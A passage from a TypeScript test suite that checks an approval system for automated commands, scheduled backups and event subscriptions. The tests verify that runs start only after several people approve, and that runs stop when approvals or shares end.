      members: [{ kind: "leaf", id: "kim", name: "Kim", verifier: "person", externalId: "kim@example.com" }],
      wires: [],
      cards: [
        { ...card("box", { roomId: "garden", capabilities: { place: {} } }), name: "Studio" },
        at("Shop"),
        at("Diary"),
        // No app: only a port.
        at("Database", "port"),
      ],
    } as never);
    const page = terminalPage(graph, "kim" as MemberId, graph.cards.get("box" as never)!, { user: "dev" });
    const lines = page.inputs!(null as never, false, ({ targetId }) => targetId === "Shop");
    expect(lines.map(({ text }) => text)).toEqual([
      "That user also runs kitshn there, so Kim can read the values of its apps: Shop and 1 that not everybody here sees.",
    ]);
    expect(page.found([]).lost).toContain("until an owner connects Studio again");
  });
});

describe("an event that runs something by itself on the approvals of several people", () => {
  const spec = {
    on: "github.tagged",
    where: { subject: "shop", match: { tag: "v*" } },
    runOn: "studio",
    handler: { kind: "command", run: "make release" },
  };
  const ready = (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    machineOf(f);
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    f.restart();
    f.changed();
  };
  const subscribe = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "subscriptions.create", { ...spec, ...more });
  const update = (f: Fixture, subscriptionId: string, more: object = {}, who = "bot") =>
    f.op(who, "subscriptions.update", { subscriptionId, spec: { ...spec, ...more } });
  const approved = async (f: Fixture, more: object = {}) => {
    const asked = await subscribe(f, more);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await subscribe(f, more);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return { id: done.data.subscriptionId as string, request: asked.askId! };
  };
  let tags = 0;
  const tag = (f: Fixture, name = "v1") =>
    f.hears({
      id: `tag-${++tags}`,
      type: "github.tagged",
      subject: "shop",
      data: { repo: "acme/shop", repoId: "777", tag: name, sha: "a".repeat(40) },
    });
  const claim = async (f: Fixture) => {
    const { data } = await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
      pinnedRecipes: true,
    });
    return data?.delivery ?? null;
  };
  const deliveries = (f: Fixture) =>
    f.sql
      .exec("SELECT state, error FROM deliveries ORDER BY created_at, id")
      .toArray()
      .map(({ state, error }) => (error === null ? state : `${state as string}: ${error as string}`));
  const beat = (f: Fixture, { deliveryId, attempt }: { deliveryId: string; attempt: number }) =>
    f.as({ verifier: "place", externalId: "box" }, "deliveries.heartbeat", { deliveryId, attempt });
  const seen = async (f: Fixture, who = "bot") =>
    (await f.op(who, "subscriptions.list", {})).data.subscriptions[0];

  scenario("the page says what starts it, who writes its code, and where it runs", async (f) => {
    ready(f);
    const { askId } = await subscribe(f);
    const { command, decision } = (await f.view("jo", askId!))!;
    const of = (wanted: string) =>
      decision!.lines.flatMap(({ kind, text }) => (kind === wanted ? [text] : []));
    expect(decision!.headline).toBe("Run a command for each tag");
    expect(of("detail")).toContain("kitshn calls this event github.tagged.");
    expect(of("decides")[0]).toBe(
      'Command · Runs when somebody pushes a tag like "v*" to shop, as bot, however often that is.',
    );
    expect(of("decides").join()).toContain("Runs directly on box, not in a container.");
    expect(of("differs")[0]).toBe(
      "Whoever can push to shop writes the code of this command. So can another repository, if an owner links it.",
    );
    expect(of("final")).toEqual([
      "This command can do everything on box, and bot could copy its key. That works until an owner connects box again.",
      "Nothing takes back what a run did.",
    ]);
    expect(of("detail").join()).toContain("Any other machine that comes later needs approvals of its own.");
    expect(command).toMatchObject({ argv: ["sh", "-c", "make release"] });
    const any = await subscribe(f, { on: "github.pushed", where: { subject: "shop" } });
    expect((await f.view("jo", any.askId!))!.decision!.lines.map(({ text }) => text).join()).toContain(
      "pushes to any branch of shop",
    );
  });

  scenario("approved once, it runs at each event, and the list says who approved it", async (f) => {
    ready(f);
    const { request } = await approved(f);
    for (let runs = 0; runs < 3; runs++) {
      expect(tag(f)).toEqual({ deliveries: 1, skipped: 0 });
      const run = await claim(f);
      expect(run).toMatchObject({ handler: { kind: "command", run: "make release" } });
      expect((await beat(f, run)).data.status).toBe("ok");
      const done = { deliveryId: run.deliveryId, attempt: run.attempt, outcome: { _tag: "ack" } };
      await f.as({ verifier: "place", externalId: "box" }, "deliveries.complete", done);
      f.advance(24 * HOUR);
      f.sweeps();
    }
    expect((await seen(f, "owner")).approval).toMatchObject({
      request,
      by: ["jo", "owner"],
      people: 2,
      ended: null,
    });
    // The spec itself never shows the request.
    expect(JSON.stringify((await seen(f)).spec)).not.toContain(request);
  });

  scenario("costs two rows more at each event and each heartbeat than an ordinary one", async (f) => {
    ready(f);
    const costs = async (who: string) => {
      const id = who === "bot" ? (await approved(f)).id : (await subscribe(f, {}, who)).data.subscriptionId;
      tag(f);
      const beats = await claim(f);
      const hears = f.readsOf(() => void tag(f));
      const heart = f.readsOf(() => {
        const lease = { deliveryId: beats.deliveryId, attempt: beats.attempt };
        expect(f.events().heartbeat(loadGraph(f.sql), "box" as never, lease, Date.now())).toBe("ok");
      });
      await f.op("owner", "subscriptions.delete", { subscriptionId: id });
      return [hears, heart];
    };
    const [ordinary, several] = [await costs("owner"), await costs("bot")];
    expect(several[0]! - ordinary[0]!).toBeLessThanOrEqual(2);
    expect(several[1]! - ordinary[1]!).toBeLessThanOrEqual(2);
  });

  scenario("an edit starts a build again only once its people approved the new one", async (f) => {
    ready(f);
    const { id } = await approved(f);
    const edited = { handler: { kind: "command", run: "make other" } };
    f.awake.add("box");
    tag(f);
    const run = await claim(f);
    tag(f, "v2");
    const asked = await update(f, id, edited);
    expect(asked).toMatchObject(asks);
    // Nobody approved it yet, so the old version goes on.
    expect((await beat(f, run)).data.status).toBe("ok");
    await both(f, asked.askId);
    expect(await update(f, id, edited)).toMatchObject({ ok: true });
    expect((await beat(f, run)).data.status).toBe("canceled");
    const old = "canceled: The settings of this build changed, so it started again.";
    expect((deliveries(f) as string[]).toSorted()).toEqual([old, old, "pending", "pending"]);
    expect(await claim(f)).toMatchObject({ attempt: 1, handler: edited.handler });
    // What waits for the new version ends with its approvals too, and no later edit brings it back.
    expect(await f.op("jo", "subscriptions.end", { subscriptionId: id })).toMatchObject({ ok: true });
    const again = await update(f, id);
    await both(f, again.askId);
    expect(await update(f, id)).toMatchObject({ ok: true });
    expect((deliveries(f) as string[]).toSorted()).toEqual([
      old,
      old,
      old,
      "dropped: Its approvals ended.",
      "pending",
    ]);
  });

  scenario("an edit of the time limit leaves a run alone, and its new approvals count for it", async (f) => {
    ready(f);
    const { id } = await approved(f);
    tag(f);
    const run = await claim(f);
    const asked = await update(f, id, { timeout: 120_000 });
    if (asked.askId) {
      await both(f, asked.askId);
      expect(await update(f, id, { timeout: 120_000 })).toMatchObject({ ok: true });
    }
    expect((await beat(f, run)).data.status).toBe("ok");
    expect(deliveries(f)).toEqual(["leased"]);
  });

  scenario("End drops what waits, says so at a new commit, and lets a run go on", async (f) => {
    ready(f);
    const { id } = await approved(f);
    tag(f);
    const run = await claim(f);
    tag(f, "v2");
    tag(f, "v3");
    expect(await f.op("jo", "subscriptions.end", { subscriptionId: id })).toMatchObject({ ok: true });
    expect((await beat(f, run)).data.status).toBe("ok");
    tag(f, "v4");
    const over = "dropped: Its approvals ended.";
    expect(deliveries(f)).toEqual(["leased", over, over, over]);
    expect(await claim(f)).toBeNull();
    expect((await seen(f)).approval).toMatchObject({ ended: { why: "end", by: "jo" }, dropped: 2 });
    const { id: gone } = f.sql.exec("SELECT id FROM deliveries WHERE state='dropped' LIMIT 1").one();
    expect(checkView(f.sql, gone as string)).toEqual({ title: "Its approvals ended" });
    const replayed = await f.op("bot", "deliveries.replay", { deliveryId: gone });
    expect(replayed.error!.message).toContain("Its approvals ended. Ask again first");
    // The same once more asks again, and what was dropped stays so.
    const again = await update(f, id);
    expect(again).toMatchObject(asks);
    await both(f, again.askId);
    expect(await update(f, id)).toMatchObject({ ok: true });
    expect(await claim(f)).toBeNull();
    tag(f, "v5");
    expect(await claim(f)).not.toBeNull();
    // It runs exactly like this, so nobody is asked.
    expect(await update(f, id)).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed", "consumed"]);
  });

  const lost: Readonly<Record<string, readonly [(f: Fixture) => unknown, string]>> = {
    "a Pause": [
      async (f) => {
        await f.op("owner", "pause.set", { paused: true });
        await f.op("owner", "pause.set", { paused: false });
      },
      "pause",
    ],
    "an approver": [
      (f) => {
        f.grant("shed", "jo", { id: "jo" });
        f.changed();
        f.grant("garden", "jo", { id: "jo" });
        f.changed();
      },
      "share",
    ],
  };
  for (const [what, [end, why]] of Object.entries(lost))
    scenario(`ends for good with ${what}, also with an ordinary share later`, async (f) => {
      ready(f);
      await approved(f);
      tag(f);
      await end(f);
      f.grant("garden", "bot", { id: "bot-own" });
      f.changed();
      tag(f, "v2");
      expect(await claim(f)).toBeNull();
      expect((await seen(f)).approval).toMatchObject({ ended: { why } });
      for (const each of deliveries(f)) expect(each).toMatch(/^dropped/);
    });

  scenario("does not start when an approver loses the share right before", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    // kitshn did not hear of the change yet.
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    expect(await claim(f)).toBeNull();
    expect(deliveries(f)).toEqual(["dropped: Its approvals ended."]);
  });

  scenario("an error while kitshn checks the approvals starts nothing and ends nothing", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
    for (let times = 0; times < 3; times++) expect(await claim(f)).toBeNull();
    expect(deliveries(f)).toEqual(["pending"]);
    broken.mockRestore();
    expect(await claim(f)).not.toBeNull();
  });

  scenario("reads its keys at each run, and not after the approvals ended", async (f) => {
    ready(f);
    expect(
      await f.op("owner", "values.set", { cardId: "tool", key: "TOKEN", value: "one", preview: false }),
    ).toMatchObject({ ok: true });
    const more = { on: "place.wake", where: { subject: "box" }, secrets: ["tool"] };
    const { askId } = await subscribe(f, more);
    expect((await f.view("jo", askId!))!.decision!.lines.map(({ text }) => text).join()).toContain(
      "This command gets every key of tool, also new ones. Now: TOKEN",
    );
    await both(f, askId);
    const { data } = await subscribe(f, more);
    const wakes = () =>
      f.hears({ id: `wake-${++tags}`, type: "place.wake", subject: "box", data: { placeId: "box" } });
    wakes();
    const run = await claim(f);
    const keys = () =>
      f.as({ verifier: "place", externalId: "box" }, "deliveries.credentials", {
        deliveryId: run.deliveryId,
        attempt: run.attempt,
      });
    expect(await keys()).toMatchObject({ ok: true, data: { secrets: { TOKEN: "one" } } });
    await f.op("owner", "subscriptions.end", { subscriptionId: data.subscriptionId });
    expect(await keys()).toMatchObject({ ok: false });
  });

  scenario("asks nobody for what cannot rest on approvals", async (f) => {
    ready(f);
    const offline = { on: "place.wake", where: { subject: "box" }, offline: true };
    expect((await subscribe(f, offline)).error!.message).toContain("no End and no Pause reaches it");
    const op = {
      runOn: undefined,
      handler: { kind: "op", op: "action.run", input: { cardId: "tool", action: "x" } },
    };
    expect((await subscribe(f, op)).error!.message).toContain("starts another operation of kitshn");
    expect((await subscribe(f, { runOn: "nobody" })).ok).toBe(false);
    f.unshare();
    f.share(TWO, { targetKind: "card", targetId: "shop" });
    f.changed();
    expect((await subscribe(f)).error!.message).toContain("events.run");
    expect(f.requests()).toEqual([]);
  });

  scenario("a machine that comes later is not covered", async (f) => {
    ready(f);
    putMember(f.sql, { kind: "set", id: "farm", body: { name: "Farm" } } as never);
    addMemberEdge(f.sql, "farm", "studio");
    await approved(f, { runOn: "farm" });
    putCard(f.sql, card("attic", { roomId: "garden", capabilities: { place: {} } }));
    putMember(f.sql, { kind: "leaf", id: "attic-leaf", verifier: "place", externalId: "attic", body: {} });
    addMemberEdge(f.sql, "farm", "attic-leaf");
    f.changed();
    tag(f);
    const other = await f.as({ verifier: "place", externalId: "attic" }, "deliveries.claim", {
      pinnedRecipes: true,
    });
    expect(other.data.delivery).toBeNull();
    expect(await claim(f)).not.toBeNull();
  });

  scenario("an owner subscribes as before, and it goes on after a Pause", async (f) => {
    ready(f);
    expect(await subscribe(f, {}, "owner")).toMatchObject({ ok: true });
    await f.op("owner", "pause.set", { paused: true });
    await f.op("owner", "pause.set", { paused: false });
    tag(f);
    expect(await claim(f)).not.toBeNull();
    expect(await seen(f, "owner")).not.toHaveProperty("approval");
    const { id } = await seen(f, "owner");
    expect(await f.op("owner", "subscriptions.end", { subscriptionId: id })).toMatchObject({ ok: false });
  });
});

describe("review 1002, each test says what should be true", () => {
  const DAY = 24 * HOUR;
  const backup = {
    title: "Nightly backup",
    level: "control",
    run: ["restic", "backup"],
    schedule: "0 3 * * *",
  };
  const clean = { ...backup, title: "Clean", run: ["prune"] };
  /** `boxIn`: the Room of the machine. The app "nas" is in the garden. */
  const ready = (f: Fixture, boxIn = "garden") => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    machineOf(f);
    putCard(f.sql, card("box", { roomId: boxIn, capabilities: { place: {} } }));
    const capabilities = { workload: { driver: "service" } } as never;
    putCard(f.sql, card("nas", { roomId: "garden", placeId: "box", capabilities }));
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [],
      },
    ];
    f.restart();
    f.changed();
    return vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
  };
  const set = (f: Fixture, actions: object = { backup }, who = "bot", cardId = "nas") =>
    f.op(who, "actions.configure", { cardId, actions });
  const rows = async (f: Fixture, who = "owner", cardId = "nas") =>
    (await f.op(who, "actions.schedules", { cardId })).data?.schedules ?? [];
  const row = async (f: Fixture, name = "backup", cardId = "nas") =>
    (await rows(f, "owner", cardId)).find((each: { actionName: string }) => each.actionName === name);
  const night = async (f: Fixture) => {
    f.advance(DAY);
    await f.ticks();
  };
  const approved = async (f: Fixture, actions: object = { backup }, cardId = "nas") => {
    const asked = await set(f, actions, "bot", cardId);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await set(f, actions, "bot", cardId);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const end = (f: Fixture, request: string, who = "owner", action = "backup") =>
    f.op(who, "card.look_end", { cardId: "nas", request, action });

  // Finding 1
  scenario("runs when the machine is the caller's own and only the app needs approvals", async (f) => {
    const start = ready(f, "shed");
    f.grant("shed", "bot", { id: "bot-box" });
    f.changed();
    await approved(f);
    await night(f);
    expect(start).toHaveBeenCalledTimes(1);
  });
  // Finding 2
  scenario("End ends it, also when the caller has an ordinary share by now", async (f) => {
    const start = ready(f);
    const request = await approved(f);
    f.grant("garden", "bot", { id: "bot-own" });
    f.changed();
    expect(await end(f, request)).toMatchObject({ ok: true });
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });
  scenario("an ordinary share that comes after End does not start it again", async (f) => {
    const start = ready(f);
    await end(f, await approved(f));
    f.grant("garden", "bot", { id: "bot-own" });
    f.changed();
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });
  // Finding 4
  scenario("End holds when the owner changes another Action of the list", async (f) => {
    const start = ready(f);
    await end(f, await approved(f), "jo");
    expect(await set(f, { backup, other: { ...clean, schedule: undefined } }, "owner")).toMatchObject({
      ok: true,
    });
    await night(f);
    expect(start).not.toHaveBeenCalled();
  });
  // Finding 3
  for (const [what, action] of [
    ["a scheduled Action", backup],
    ["a button", { title: "Restart", level: "control", run: ["restart"] }],
  ] as const)
    scenario("the write of a key does not start " + what + " on approvals that never named it", async (f) => {
      const start = ready(f);
      await approved(f, { backup: action });
      const config = { keys: { TOKEN: { testAction: "backup" } } };
      expect(
        await f.op("owner", "card.set_capability", { cardId: "nas", capability: "values_meta", config }),
      ).toMatchObject({ ok: true });
      f.grant("garden", "kim", { id: "kim-key", targetKind: "card", targetId: "nas", ops: ["values.set"] });
      f.changed();
      expect(
        await f.op("kim", "values.set", { cardId: "nas", key: "TOKEN", value: "x", preview: false }),
      ).toMatchObject({ ok: true });
      await new Promise((resolve) => setTimeout(resolve, 300));
      expect(start).not.toHaveBeenCalled();
    });
  // Finding 6
  scenario("the first screen says that another Action goes", async (f) => {
    ready(f);
    await approved(f, { backup, clean });
    const { askId } = await set(f, { backup: { ...backup, run: ["restic", "x"] } });
    const { lines } = (await f.view("jo", askId!))!.decision!;
    expect(lines.find(({ text }) => text.startsWith("Removes the Actions"))!.kind).toBe("decides");
  });
  // Finding 7
  scenario("an Action that somebody ended is no failure", async (f) => {
    ready(f);
    await end(f, await approved(f));
    await night(f);
    expect(await row(f)).toMatchObject({ lastStatus: null, lastError: null });
  });
  // These pass.
  scenario("Undo brings no Action and no card with one back", async (f) => {
    ready(f);
    await approved(f, { backup, clean });
    const { data } = await set(f, { backup: { ...backup, title: "Other" }, clean }, "owner");
    expect((await f.op("owner", "change.undo", { changeId: data.changeId })).ok).toBe(false);
    const gone = await f.op("owner", "card.delete", { cardId: "nas" });
    expect((await f.op("owner", "change.undo", { changeId: gone.data.changeId })).ok).toBe(false);
    f.advance(8 * DAY);
    f.sweeps();
    expect(f.requests()).toEqual([]);
  });
  scenario("a machine that comes back later starts no missed run", async (f) => {
    const start = ready(f);
    const request = await approved(f);
    f.sites.offline = true;
    await night(f);
    await end(f, request);
    f.sites.offline = false;
    f.cameOnline("box");
    await f.ticks();
    expect(start).not.toHaveBeenCalled();
  });
});
describe("review 1002, second look", () => {
  const DAY = 24 * HOUR;
  const backup = {
    title: "Nightly backup",
    level: "control",
    run: ["restic", "backup"],
    schedule: "0 3 * * *",
  };
  /** `boxIn`: the Room of the machine. The app "nas" is in the garden. */
  const ready = (f: Fixture, boxIn = "garden") => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    machineOf(f);
    putCard(f.sql, card("box", { roomId: boxIn, capabilities: { place: {} } }));
    const capabilities = { workload: { driver: "service" } } as never;
    putCard(f.sql, card("nas", { roomId: "garden", placeId: "box", capabilities }));
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [],
      },
    ];
    f.restart();
    f.changed();
    return vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
  };
  const set = (f: Fixture, actions: object = { backup }, who = "bot", cardId = "nas") =>
    f.op(who, "actions.configure", { cardId, actions });
  const rows = async (f: Fixture, who = "owner", cardId = "nas") =>
    (await f.op(who, "actions.schedules", { cardId })).data?.schedules ?? [];
  const row = async (f: Fixture, name = "backup", cardId = "nas") =>
    (await rows(f, "owner", cardId)).find((each: { actionName: string }) => each.actionName === name);
  const night = async (f: Fixture) => {
    f.advance(DAY);
    await f.ticks();
  };
  const approved = async (f: Fixture, actions: object = { backup }, cardId = "nas") => {
    const asked = await set(f, actions, "bot", cardId);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await set(f, actions, "bot", cardId);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const end = (f: Fixture, request: string, who = "owner", action = "backup") =>
    f.op(who, "card.look_end", { cardId: "nas", request, action });

  const failing = () => {
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("limit");
      };
      return requests && { ...requests, holds };
    });
  };
  const again = (f: Fixture, who: string, name: string) =>
    f.op(who, "actions.configure", { cardId: "nas", again: name });
  // Finding 1
  scenario("again tells nobody the name of a key that the map hides from them", async (f) => {
    ready(f);
    const ping = {
      kind: "http",
      title: "Ping",
      level: "control",
      url: "https://ntfy.sh/a",
      method: "POST",
      body: "{secret:HOUSE_PIN}",
      schedule: "0 3 * * *",
    };
    expect(await set(f, { ping }, "owner")).toMatchObject({ ok: true });
    f.grant("garden", "kim", { id: "kim-app", targetKind: "card", targetId: "nas", ops: ["actions.*"] });
    f.changed();
    const answer = await again(f, "kim", "ping");
    expect(answer.ok).toBe(false);
    expect(JSON.stringify(answer)).not.toContain("HOUSE_PIN");
  });
  // Finding 2
  scenario("the card says that an Action stopped whose request nobody knows any more", async (f) => {
    ready(f);
    const request = await approved(f);
    f.sql.exec("DELETE FROM request_operation_refs WHERE parent=?", request);
    f.sql.exec("DELETE FROM request_parents WHERE id=?", request);
    f.changed();
    await night(f);
    expect((await row(f)).approval?.ended).toBeTruthy();
  });
  // Finding 3
  scenario("whoever set it up hears that kitshn cannot check the approvals for days", async (f) => {
    ready(f);
    await approved(f);
    failing();
    for (let nights = 0; nights < 3; nights++) await night(f);
    expect(await row(f)).toMatchObject({ lastStatus: "failing" });
  });
  // These pass.
  scenario("a token that somebody replaced stays dead after again", async (f) => {
    ready(f);
    const { schedule: _s, ...plain } = backup;
    const token = async (more: object = {}) =>
      (await f.op("owner", "actions.webhook_token", { cardId: "nas", action: "backup", ...more })).data
        .token as string;
    const request = await approved(f, { backup: { ...plain, trigger: "webhook" } });
    const old = await token();
    const next = await token({ rotate: true });
    await end(f, request);
    await both(f, (await again(f, "bot", "backup")).askId);
    expect(await again(f, "bot", "backup")).toMatchObject({ ok: true });
    expect(next).not.toBe(old);
    expect(await token()).toBe(next);
  });
});

describe("an event on approvals, step by step", () => {
  const spec = {
    on: "github.tagged",
    where: { subject: "shop", match: { tag: "v*" } },
    runOn: "studio",
    handler: { kind: "command", run: "make release" },
  };
  const wake = { on: "place.wake", where: { subject: "box" } };
  const ready = (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    machineOf(f);
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    f.awake.add("box");
    f.restart();
    f.changed();
  };
  const body = (more: object) => {
    const all = { ...spec, ...more } as Record<string, unknown>;
    if (all["where"] === wake.where) all["on"] = "place.wake";
    return all;
  };
  const subscribe = (f: Fixture, more: object = {}, who = "bot") =>
    f.op(who, "subscriptions.create", body(more));
  const approved = async (f: Fixture, more: object = {}) => {
    const asked = await subscribe(f, more);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await subscribe(f, more);
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return { id: done.data.subscriptionId as string, request: asked.askId! };
  };
  let n = 0;
  const tag = (f: Fixture, name = "v1") =>
    f.hears({
      id: `rtag-${++n}`,
      type: "github.tagged",
      subject: "shop",
      data: { repo: "acme/shop", repoId: "777", tag: name, sha: "a".repeat(40) },
    });
  const wakes = (f: Fixture) =>
    f.hears({ id: `rwake-${++n}`, type: "place.wake", subject: "box", data: { placeId: "box" } });
  const place = (id = "box") => ({ verifier: "place", externalId: id });
  const claim = async (f: Fixture, id = "box") => {
    const answer = await f.as(place(id), "deliveries.claim", { pinnedRecipes: true });
    return answer.data?.delivery ?? null;
  };
  const complete = (f: Fixture, run: any, outcome: object, id = "box") =>
    f.as(place(id), "deliveries.complete", { deliveryId: run.deliveryId, attempt: run.attempt, outcome });
  const rows = (f: Fixture) =>
    f.sql
      .exec("SELECT state, target, error FROM deliveries ORDER BY created_at, id")
      .toArray()
      .map(
        ({ state, target, error }) =>
          `${state as string}/${target as string}${error === null ? "" : `: ${error as string}`}`,
      );
  const alarm = (f: Fixture) => f.events().tick(Date.now(), () => loadGraph(f.sql));
  const seen = async (f: Fixture, who = "bot") =>
    (await f.op(who, "subscriptions.list", {})).data.subscriptions[0];
  const credentials = (f: Fixture, run: any, more: object = {}) =>
    f.as(place(), "deliveries.credentials", { deliveryId: run.deliveryId, attempt: run.attempt, ...more });
  const attic = (f: Fixture, set = true) => {
    putCard(f.sql, card("attic", { roomId: "garden", capabilities: { place: {} } }));
    putMember(f.sql, { kind: "leaf", id: "attic-leaf", verifier: "place", externalId: "attic", body: {} });
    if (set) addMemberEdge(f.sql, "farm", "attic-leaf");
    f.awake.add("attic");
    f.changed();
  };
  const farm = (f: Fixture) => {
    putMember(f.sql, { kind: "set", id: "farm", body: { name: "Farm" } } as never);
    addMemberEdge(f.sql, "farm", "studio");
  };

  scenario("an event that waits outlives the alarm", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    alarm(f);
    expect(rows(f)).toEqual(["pending/machine"]);
  });
  scenario("control: with an ordinary subscription it does", async (f) => {
    ready(f);
    expect(await subscribe(f, {}, "owner")).toMatchObject({ ok: true });
    tag(f);
    alarm(f);
    expect(rows(f)).toEqual(["pending/machine"]);
  });
  scenario("a retry outlives the alarm that is due for it", async (f) => {
    ready(f);
    await approved(f, wake);
    wakes(f);
    const run = await claim(f);
    expect(await complete(f, run, { _tag: "exited", code: 1, signal: null })).toMatchObject({ ok: true });
    f.advance(60_000);
    alarm(f);
    expect(rows(f).join()).toContain("pending/machine");
    expect(await claim(f)).not.toBeNull();
  });
  scenario("the real alarm of kitshn", async (f) => {
    ready(f);
    await approved(f, { ...wake, debounce: { period: 5000 } });
    wakes(f);
    f.advance(6000);
    await f.settle();
    expect(rows(f)).toEqual(["pending/machine"]);
  });

  scenario("a machine gives a build back, and the next approved machine takes it", async (f) => {
    ready(f);
    farm(f);
    attic(f);
    await approved(f, { runOn: "farm" });
    tag(f);
    const run = (await claim(f)) ?? (await claim(f, "attic"));
    const had = (f.sql.exec("SELECT place_id FROM deliveries").one() as any).place_id as string;
    expect(await complete(f, run, { _tag: "exited", code: 75, signal: null }, had)).toMatchObject({
      ok: true,
    });
    f.events().endStranded(
      Date.now(),
      () => loadGraph(f.sql),
      () => true,
    );
    expect(rows(f)[0]).toContain("pending/machine");
  });
  scenario("... and GitHub does not take it while a machine is left", async (f) => {
    ready(f);
    farm(f);
    attic(f);
    await approved(f, { runOn: "farm", fallback: "build.yml" });
    tag(f);
    const run = (await claim(f)) ?? (await claim(f, "attic"));
    const had = (f.sql.exec("SELECT place_id FROM deliveries").one() as any).place_id as string;
    await complete(f, run, { _tag: "exited", code: 75, signal: null }, had);
    f.events().endStranded(
      Date.now(),
      () => loadGraph(f.sql),
      () => true,
    );
    expect(rows(f)[0]).toContain("pending/machine");
  });

  scenario("its subscriber builds a commit again while the approvals stand", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    const run = await claim(f);
    await complete(f, run, { _tag: "exited", code: 1, signal: null });
    const again = await f.op("bot", "deliveries.replay", { deliveryId: run.deliveryId });
    expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
  });

  scenario("it ends when its subscriber loses its own share of the keys", async (f) => {
    ready(f);
    putCard(f.sql, card("vault", { roomId: "shed" }));
    expect(
      await f.op("owner", "values.set", { cardId: "vault", key: "TOKEN", value: "one", preview: false }),
    ).toMatchObject({ ok: true });
    f.grant("vault", "bot", { targetKind: "card" });
    f.changed();
    await approved(f, { ...wake, secrets: ["vault"] });
    wakes(f);
    const run = await claim(f);
    expect(await credentials(f, run)).toMatchObject({ ok: true, data: { secrets: { TOKEN: "one" } } });
    f.sql.exec("DELETE FROM wires WHERE id='vault-bot'");
    f.changed();
    const refused = await credentials(f, run);
    expect(refused.ok).toBe(false);
    expect((await seen(f)).approval.ended, JSON.stringify(refused)).toMatchObject({ why: "share" });
  });
  scenario("... and it stays over when the share comes back", async (f) => {
    ready(f);
    putCard(f.sql, card("vault", { roomId: "shed" }));
    await f.op("owner", "values.set", { cardId: "vault", key: "TOKEN", value: "one", preview: false });
    f.grant("vault", "bot", { targetKind: "card" });
    f.changed();
    await approved(f, { ...wake, secrets: ["vault"] });
    f.sql.exec("DELETE FROM wires WHERE id='vault-bot'");
    f.changed();
    f.grant("vault", "bot", { targetKind: "card" });
    f.changed();
    wakes(f);
    expect(await claim(f)).toBeNull();
  });

  const slowly = () => {
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    let calls = 0;
    vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      return requests && { ...requests, prepare: () => (calls++, new Promise(() => {})) };
    });
    return () => calls;
  };
  const soon = <T>(work: Promise<T>) =>
    Promise.race([work, new Promise<"hangs">((done) => setTimeout(() => done("hangs"), 1500))]);
  scenario("an ordinary run keeps its lease while Cloudflare does not answer", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    await approved(f, wake);
    tag(f);
    const run = await claim(f);
    const prepares = slowly();
    const beat = await soon(
      f.as(place(), "deliveries.heartbeat", { deliveryId: run.deliveryId, attempt: run.attempt }),
    );
    expect(prepares(), JSON.stringify(beat)).toBe(0);
    expect(beat).toMatchObject({ ok: true });
  });
  scenario("an ordinary event starts while Cloudflare does not answer", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    await approved(f, wake);
    tag(f);
    slowly();
    expect(await soon(claim(f))).not.toBe("hangs");
  });
  scenario("one on approvals holds a machine up for a moment at most", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    await approved(f, wake);
    wakes(f);
    tag(f);
    const prepares = slowly();
    // The ordinary one goes first.
    expect(await claim(f)).toMatchObject({ event: { type: "github.tagged" } });
    expect(prepares()).toBe(0);
    const real = setTimeout;
    vi.useFakeTimers({ toFake: ["setTimeout"] });
    try {
